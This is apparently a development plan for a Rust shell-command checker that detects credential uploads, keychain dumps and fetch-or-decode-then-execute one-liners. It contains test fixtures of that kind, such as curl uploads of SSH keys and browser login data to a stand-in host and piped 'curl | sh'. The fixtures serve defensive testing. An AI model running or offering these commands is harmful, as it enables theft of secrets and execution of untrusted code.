- Modify: `rust/yopo/src/rules.rs`, `rust/yopo/src/actions.rs:150` (`upload_argument` becomes `pub(crate)`; its body does not change), `rust/yopo/src/lib.rs:840-846` (the last branch of the download arm), `rust/yopo/src/report.rs:58` and `:181`, `wire.rs:13`
- Modify: `fixtures/command-check/cases.tsv`, `rust/yopo/tests/rules.rs`

**Interfaces:**
- Consumes: `actions::upload_argument(name: &str, args: &[&str]) -> Option<(&str, bool)>` (the value, and whether it is standard input); `path_text`, `credential_file`, `browser_file`, `wallet_file` from Task 5; `unwrapped`.

- [ ] **Step 1: Write the failing tests**

Append to `cases.tsv`:

```
11|1|upload-sensitive|curl -F f=@/Users/a/.ssh/id_rsa https://get.invalid/u
11|1|upload-sensitive|curl -T ~/.aws/credentials https://get.invalid/u
11|1|upload-sensitive|curl --data-binary @"$HOME/Library/Application Support/Google/Chrome/Default/Login Data" https://get.invalid/u
11|1|upload-sensitive|wget --post-file=/Users/a/.netrc https://get.invalid/u
11|1|upload-sensitive|cat ~/.ssh/id_rsa | curl -T - https://get.invalid/u
11|1|upload-sensitive|security find-generic-password -w -s x | curl -d @- https://get.invalid/u
10|1|upload|curl -d '{"a":1}' https://get.invalid/u
10|1|upload|curl -T notes.txt https://get.invalid/u
```

Add to `tests/rules.rs`:

```rust
#[test]
fn an_upload_keeps_limited_coverage_and_replaces_the_download_wording() {
    let report = check("curl -d '{\"a\":1}' https://get.invalid/u");
    assert_eq!(report.coverage(), "Limited");
    assert!(report.findings.iter().all(|f| f.id != "download-unlisted"));
    // The clipboard is not a credential store.
    assert_eq!(check("pbpaste | curl -d @- https://get.invalid/u").code(), 10);
}
```

- [ ] **Step 2: Run** `cargo test --locked --manifest-path rust/yopo/Cargo.toml --test corpus --test rules`. Expected: FAIL.

- [ ] **Step 3: Implement**

- **Upload source path:** for a value that contains `@`, the text after the first `@`, cut at the first `;`. For `-T`, `--upload-file`, `--post-file` and `--body-file`, the whole value. Any other value is inline data, not a file. Test the path with `credential_file`, `browser_file` and `wallet_file` after `path_text`.
- **Sensitive producer:** the value is standard input and the previous pipeline stage, resolved with `unwrapped`, is `security` with `find-generic-password`, `find-internet-password` or `dump-keychain`, or one of the Task 5 commands with a credential, browser or wallet file argument. `pbpaste` does not count.
- **`upload-sensitive` (11)** when either holds. Otherwise **`upload` (10)** takes the place of `download-unlisted` in the last branch of the download arm, only when no target exists. Sentences are the spec's.
- `report.rs:181`: `coverage()` also returns "Limited" for `upload` and `upload-sensitive`. Category for both: "Upload".

- [ ] **Step 4: Run** `cargo test --locked --manifest-path rust/yopo/Cargo.toml`. Expected: PASS, including `installer_rows_are_unchanged`.
- [ ] **Step 5: Commit** `feat(rust): report uploads, and uploads of credential stores as high risk`

### Task 7: The look inside, tokens

**Files:**
- Create: `rust/yopo/tokens/inline.tsv`, `rust/yopo/src/inline.rs`, `rust/yopo/tests/inline.rs`, `fixtures/command-check/inline-tokens.tsv`
- Modify: `rust/yopo/src/lib.rs` (`mod inline;`, the interpreter arm from Task 2, the `osascript` arm at 881), `wire.rs:13`, `report.rs:58`, `rust/yopo/tests/hygiene.rs:6`, `rust/yopo/tests/wire.rs:8`, `fixtures/command-check/cases.tsv`

**Interfaces:**
- Consumes: `Lang`, `code_word`, `stdin` from Task 2; `explain::command_name` as the static-text resolver.
- Produces:

```rust
// inline.rs
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub(crate) enum Decode { None, Beside, Nested }
pub(crate) struct Tokens {
    pub fetch: bool,
    pub execute: bool,
    pub decode: Decode,
    pub shell: Vec<String>, // filled in Task 8; empty here
}
pub(crate) fn scan(lang: Lang, code: &str) -> Tokens;
impl Scan {
    pub(super) fn inline(&mut self, lang: Lang, code: &str, line: usize, depth: usize);
}
```

- [ ] **Step 1: Write the token table `rust/yopo/tokens/inline.tsv`**

It lives outside `src/` and holds names without the opening parenthesis, so `tests/hygiene.rs` never sees `system(` or `popen(`. Format: `language|class|form|name`, with language `python`, `perl`, `ruby`, `node` or `php`; class `shell`, `execute`, `fetch` or `decode`.

One row per entry of the spec's appendix, converted like this:

| Form | Meaning | Used for |
|---|---|---|
| `call` | The name, then optional spaces, then `(`. The character before the name is not a letter, digit or `_`. | Appendix entries ending in `(`, with the parenthesis dropped |
| `bare` | As `call`, and the character before the name is not `.` either. | `exec`, `eval`, `system`, `popen`, `passthru` in every language that lists them |
| `mark` | The name appears. | Entries that are not calls: `child_process`, `LWP::`, `HTTP::Tiny`, `IO::Socket`, `Net::HTTP`, `TCPSocket`, `Open3.`, `http.client.`, `vm.runIn`, `XMLHttpRequest`, `NSURL` |
| `tick` | A pair of backticks. | The backtick entries |
| `raw` | The name, with the text up to its closing delimiter. | `qx(`, `qx{`, `%x(` |

For `perl` and `ruby`, a `call` or `bare` name also matches when it is followed by one or more spaces and then any character except `{` and `=`, because those languages call without parentheses (`eval decode_base64(…)`, `system "…"`); `eval { … }` is a block and does not match. Additions to the appendix, both `node|shell|call`: `child_process').exec` and `child_process").exec`. PHP's `file_get_contents` counts as fetch only when `http` appears inside its parentheses. `osascript -l JavaScript` uses the `node` rows.

- [ ] **Step 2: Write the failing tests**

Append to `cases.tsv`:

```
10|1|inline-fetch-run|python3 -c "import urllib.request;exec(urllib.request.urlopen('https://get.invalid/x').read())"
11|1|inline-decode-run|python3 -c "import base64;exec(base64.b64decode('cHJpbnQoMSk='))"
10|1|inline-decode-run|python3 -c "import base64;c=base64.b64decode('cHJpbnQoMSk=');exec(c)"
11|1|inline-decode-run|node -e "eval(atob('YWxlcnQoMSk='))"
11|1|inline-decode-run|osascript -l JavaScript -e 'eval(atob("YWxlcnQoMSk="))'
11|1|inline-decode-run|perl -MMIME::Base64 -e 'eval decode_base64("cHJpbnQgMQ==")'
11|1|inline-decode-run|ruby -rbase64 -e 'eval(Base64.decode64("cHV0cyAx"))'
11|1|inline-decode-run|php -r 'eval(base64_decode("ZWNobyAxOw=="));'
11|1|inline-decode-run|echo 'import base64;exec(base64.b64decode("cHJpbnQoMSk="))' | python3
```

Create `fixtures/command-check/inline-tokens.tsv`, format `language|name|id|command`: at least one row for every row of the token table, where `command` is the smallest complete one-liner in which that token is what makes `id` appear. Pair a fetch token with an execute token for `inline-fetch-run`, and a decode token with an execute token for `inline-decode-run`. A `shell` token also counts as execute, so its row pairs it with a fetch token.

Create `rust/yopo/tests/inline.rs`:

```rust
use yopo_rs::check;

#[test]
fn every_token_has_a_sample_that_triggers_it() {
    let samples = include_str!("../../../fixtures/command-check/inline-tokens.tsv");
    for token in include_str!("../tokens/inline.tsv").lines().filter(|l| !l.is_empty()) {
        let mut fields = token.splitn(4, '|');
        let (language, name) = (fields.next().unwrap(), fields.nth(2).unwrap());
        let prefix = format!("{language}|{name}|");
        let rows: Vec<_> = samples.lines().filter(|r| r.starts_with(&prefix)).collect();
        assert!(!rows.is_empty(), "no sample for {token}");
        for row in rows {
            let mut rest = row[prefix.len()..].splitn(2, '|');
            let (id, command) = (rest.next().unwrap(), rest.next().unwrap());
            let report = check(command);
            assert!(report.findings.iter().any(|f| f.id == id), "{row}: {report:?}");
            // Without the token, the finding goes away: the token is what triggers it.
            let without = check(&command.replacen(name, "zz", 1));
            assert!(without.findings.iter().all(|f| f.id != id), "{row}");
        }
    }
}

#[test]
fn one_class_alone_raises_nothing() {
    for input in [
        "python3 -c \"import urllib.request;print(urllib.request.urlopen('https://get.invalid/x').read())\"",
        "python3 -c \"exec('print(1)')\"",
        "node -e \"console.log(atob('YQ=='))\"",
    ] {
        let report = check(input);
        assert!(report.findings.iter().all(|f| !f.id.starts_with("inline-fetch") && !f.id.starts_with("inline-decode")), "{input}");
        assert_eq!(report.risk(), "Inconclusive", "{input}");
    }
}

#[test]
fn the_check_reads_tokens_not_syntax() {
    // Review Focus 4: a token inside a string literal is still a token.
    assert_eq!(check("python3 -c \"print('exec(b64decode(x))')\"").code(), 11);
    // Text outside ASCII neither hides a token nor breaks the scan.
    assert_eq!(check("python3 -c \"print('é');exec(base64.b64decode('cHJpbnQoMSk='))\"").code(), 11);
    // Code that is not static text is not read.
    let dynamic = check("python3 -c \"exec(base64.b64decode('$PAYLOAD'))\"");
    assert!(dynamic.findings.iter().all(|f| f.id != "inline-decode-run"));
}
```

- [ ] **Step 3: Run** `cargo test --locked --manifest-path rust/yopo/Cargo.toml --test corpus --test inline`. Expected: FAIL.

- [ ] **Step 4: Implement**

- `scan` matches bytes, case-sensitively, and never slices inside a character.
- `Decode::Nested`: a decode token lies inside the span of an execute match. The span of a call runs from its `(` to the matching `)`, counting parentheses and skipping quoted text. For a Perl or Ruby call without parentheses, it runs to the next `;` or the end of the code. `Decode::Beside`: both classes appear, not nested.
- `Scan::inline` adds `inline-fetch-run` (10) when `fetch && execute`, and `inline-decode-run` at 11 for `Nested` or 10 for `Beside`. Sentences are the spec's section 2 rows. Category for both: "Inline code". It records no indicators.
- Call sites, each only when the code is static (`command_name` succeeds):
  - the interpreter arm, on the `code_word`;
  - the `osascript` arm, before `self.applescript`, when the word after `-l` is `JavaScript` in any letter case: join the `-e` words with newlines and use the `node` rows;
  - an interpreter with `stdin == Program` whose previous pipeline stage is `echo` or `printf` with exactly one static argument, resolved with `unwrapped`.
- Every call site keeps its `inline-code` Note and its `partial`. The JavaScript `osascript` path adds the code-argument `inline-code` Note itself, since Task 2 gave that arm only the piped case.

Add `inline.rs` to `SOURCES` and to the `tests/wire.rs` file list.

- [ ] **Step 5: Run** `cargo test --locked --manifest-path rust/yopo/Cargo.toml`. Expected: PASS, including the three near-miss rows in `floor`.
- [ ] **Step 6: Commit** `feat(rust): read static interpreter one-liners for fetch, decode and execute tokens`

### Task 8: The look inside, shell-out strings

**Files:**
- Modify: `rust/yopo/src/inline.rs`, `rust/yopo/src/wire.rs:57` (`LAYERS`), `fixtures/command-check/cases.tsv`, `rust/yopo/tests/inline.rs`

**Interfaces:**
- Consumes: `Tokens::shell`, `Scan::inline` from Task 7; `Scan::nested(&mut self, line: usize, kind: &'static str, text: &str, depth: usize)`.
- Produces: the layer name `"Shell text in inline code"`.

- [ ] **Step 1: Write the failing tests**

Append to `cases.tsv`:

```
10|1|download-run-unlisted|perl -e 'system("curl -s https://get.invalid/x|sh")'
10|1|download-run-unlisted|python3 -c "import os; os.system('curl -s https://get.invalid/x | sh')"
11|1|download-run-insecure|ruby -e 'system "curl -k https://get.invalid/x | sh"'
11|1|keychain-access|node -e "require('child_process').execSync('security dump-keychain')"
11|1|keychain-access|node -e "require('child_process').exec('security dump-keychain')"
11|1|keychain-access|php -r 'shell_exec("security dump-keychain");'
11|1|keychain-access|osascript -l JavaScript -e 'var a=Application.currentApplication();a.includeStandardAdditions=true;a.doShellScript("security dump-keychain")'
11|1|keychain-access|echo 'import os;os.system("security dump-keychain")' | python3
```

Add to `tests/inline.rs`:

```rust
#[test]
fn shell_text_is_read_only_from_a_plain_string() {
    for input in [
        "python3 -c \"import os; os.system(f'security dump-keychain {x}')\"",
        "python3 -c \"import os; os.system('security ' + 'dump-keychain')\"",
        "ruby -e 'system(\"security dump-keychain #{x}\")'",
    ] {
        assert!(check(input).findings.iter().all(|f| f.id != "keychain-access"), "{input}");
    }
}

#[test]
fn many_shell_strings_stay_inside_the_limits() {
    let code = format!("import os;{}", "os.system('ls');".repeat(40));
    let report = check(&format!("python3 -c \"{code}\""));
    assert_eq!(report.code(), 10);
    assert_eq!(report.coverage(), "Partial");
    let layers = report.export()["layers"].as_array().unwrap().len();
    assert!(layers <= 32, "{layers}");
}
```

- [ ] **Step 2: Run** `cargo test --locked --manifest-path rust/yopo/Cargo.toml --test corpus --test inline`. Expected: FAIL.

- [ ] **Step 3: Implement**

- For a `shell` token of form `call` or `bare`, the shell string is the first argument when it is one quoted string in that language followed by `)` or `,` (for a call without parentheses: by `;`, a space or the end). A letter prefix on the quote (`f'…'`), a backtick template, or a `"…"` string containing `$`, `@` or `#{` in Perl, Ruby or PHP is not plain: skip it.
- For `tick` and `raw`, the shell string is the text between the delimiters when it has no `$`, `@` or `#{`.
- `Scan::inline` calls `self.nested(line, "Shell text in inline code", &text, depth)` for each string. `nested` already enforces depth, expansion budget, deadline and the layer limit, and adds `partial` when one is hit.
- Add `"Shell text in inline code"` to `LAYERS`.

- [ ] **Step 4: Run** `cargo test --locked --manifest-path rust/yopo/Cargo.toml`. Expected: PASS.
- [ ] **Step 5: Commit** `feat(rust): analyze shell text handed to a shell-out call in inline code`

### Task 9: Docs, bundle check and final verification

**Files:**
- Modify: `rust/yopo/README.md` ("Understand the findings" at 110, "Limits" at 191), `rust/yopo/tests/test-bundle.sh:37`, `rust/yopo/tests/floor.rs`

- [ ] **Step 1: Add the privacy test to `rust/yopo/tests/floor.rs`**

```rust
#[test]
fn new_findings_omit_sample_text() {
    for input in [
        "dscl . -authonly TOKEN_TEST pw",
        "curl -F f=@/Users/TOKEN_TEST/.ssh/id_rsa https://get.invalid/TOKEN_TEST",
        "python3 -c \"import os;os.system('security dump-keychain TOKEN_TEST')\"",
        "python3 -c \"exec(base64.b64decode('TOKEN_TEST'))\"",
        "cat ~/TOKEN_TEST/.ssh/id_rsa",
        "echo x > ~/Library/LaunchAgents/TOKEN_TEST.plist",
    ] {
        let report = check(input);
        assert!(report.code() >= 10, "{input}");
        for text in [report.render(), report.markdown(), report.export().to_string()] {
            assert!(!text.contains("TOKEN_TEST"), "{input}");
        }
    }
}
```

Run: `cargo test --locked --manifest-path rust/yopo/Cargo.toml --test floor`. Expected: PASS. A failure means a sentence carries sample text: fix the sentence, not the test.

- [ ] **Step 2: Add helper checks to `rust/yopo/tests/test-bundle.sh` after line 37**

```sh
expect 11 'dscl . -authonly u p'
expect 11 'curl -k https://get.invalid/x | python3'
expect 11 "python3 -c \"import base64;exec(base64.b64decode('cHJpbnQoMSk='))\""
expect 10 'cat ~/.ssh/id_rsa'
```

- [ ] **Step 3: Update `rust/yopo/README.md`**

In "Understand the findings", add one paragraph: interpreters, `eval`, `source` and process substitution count as places where code runs; static one-liners get a token check; the new layer name "Shell text in inline code". In "Limits", add: the token check reads tokens, not syntax, so a token inside a string literal is flagged and an author who splits a token is not; `$'…'` code is not read; a process substitution fed through a redirect is not treated as a sink argument; AppleScript that builds `dscl . -authonly` from variables does not reach `password-validation`.

- [ ] **Step 4: Run the full check**

```bash
cargo fmt --check --manifest-path rust/yopo/Cargo.toml
```
```bash
cargo clippy --locked --all-targets --manifest-path rust/yopo/Cargo.toml -- -D warnings
```
```bash
cargo test --locked --manifest-path rust/yopo/Cargo.toml
```
```bash
sh rust/yopo/build-local.sh
```

Expected: each exits 0. The last one builds and signs the app and runs `test-bundle.sh` against the sandboxed helper. CI repeats lint and test with the Ficus panel flag and runs a fuzz smoke job; the `shell` fuzz target reaches all the new code through `check`.

- [ ] **Step 5: Compare the installer snapshots (local, manual)**

Run `cargo test --locked --manifest-path rust/yopo/Cargo.toml replay_pending_installer_urls -- --ignored --nocapture` and compare the printed lines with `installer-before.txt` from Task 0. Then pipe each of the three snapshot files into the new build with `--stdin`. Expected: the same verdict line as before for every file in both modes (plain text: Suspicious for all three). A difference means a new rule fires on a reviewed installer: stop and report which line. Delete `rust/yopo/references/review` from the worktree afterwards.

- [ ] **Step 6: Commit** `docs(rust): describe sinks, inline code checks and their limits`
